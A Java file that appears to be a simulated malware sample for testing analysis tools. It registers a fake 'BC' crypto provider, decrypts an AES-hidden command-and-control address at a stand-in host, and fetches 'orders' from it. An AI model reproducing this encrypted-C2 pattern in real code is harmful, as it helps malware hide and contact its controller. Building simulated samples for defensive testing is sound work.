package dev.javabyte.guest.sim;

import java.io.InputStream;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.security.Provider;
import java.security.Security;
import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

/**
 * Simulated sample that brings its own security provider, as samples with a bundled
 * BouncyCastle do: it registers the provider under the name BC and asks it, by name and as an
 * object, for the algorithms that decrypt its server address. The provider here is a table
 * only; the names it is asked for are the ones BouncyCastle answers to.
 */
public final class OwnProvider {

    /** Stands for {@code org.bouncycastle.jce.provider.BouncyCastleProvider}. */
    static final class BundledProvider extends Provider {
        private static final long serialVersionUID = 1L;

        BundledProvider() {
            super("BC", 1.78, "bundled provider");
            put("Cipher.AES", "bundled.AesSpi");
            put("MessageDigest.SHA-256", "bundled.Sha256Spi");
        }
    }

    public static void main(String[] args) throws Exception {
        Provider provider = new BundledProvider();
        System.out.println("registered: " + (Security.addProvider(provider) > 0) + ", again: " + Security.addProvider(provider));
        System.out.println("looked up: " + (Security.getProvider("BC") == provider) + ' ' + provider.getName()
                + ' ' + provider.getProperty("Cipher.AES"));

        byte[] keyBytes = MessageDigest.getInstance("SHA-256", "BC").digest("s3cret".getBytes(StandardCharsets.UTF_8));
        SecretKeySpec key = new SecretKeySpec(keyBytes, "AES");
        IvParameterSpec iv = new IvParameterSpec(new byte[16]);

        // The address as the sample would carry it: encrypted, here with the JDK's own cipher.
        Cipher packer = Cipher.getInstance("AES/CBC/PKCS5Padding");
        packer.init(Cipher.ENCRYPT_MODE, key, iv);
        byte[] hidden = packer.doFinal("http://c2.provider.test/gate".getBytes(StandardCharsets.UTF_8));

        Cipher cipher = Cipher.getInstance("AES/CBC/PKCS7Padding", "BC");
        cipher.init(Cipher.DECRYPT_MODE, key, iv);
        String server = new String(cipher.doFinal(hidden), StandardCharsets.UTF_8);
        System.out.println("config: " + server + " (cipher of " + cipher.getProvider().getName() + ')');

        Mac mac = Mac.getInstance("HMAC-SHA256", provider);
        mac.init(key);
        System.out.println("mac bytes: " + mac.doFinal(hidden).length);

        try {
            MessageDigest.getInstance("Whirlpool", "BC");
            System.out.println("whirlpool present");
        } catch (NoSuchAlgorithmException e) {
            System.out.println("no whirlpool");
        }

        try (InputStream in = new URL(server).openStream()) {
            System.out.println("orders: " + new String(in.readAllBytes(), StandardCharsets.UTF_8));
        }

        Security.removeProvider("BC");
        System.out.println("after removal: " + Security.getProvider("BC"));
    }
}
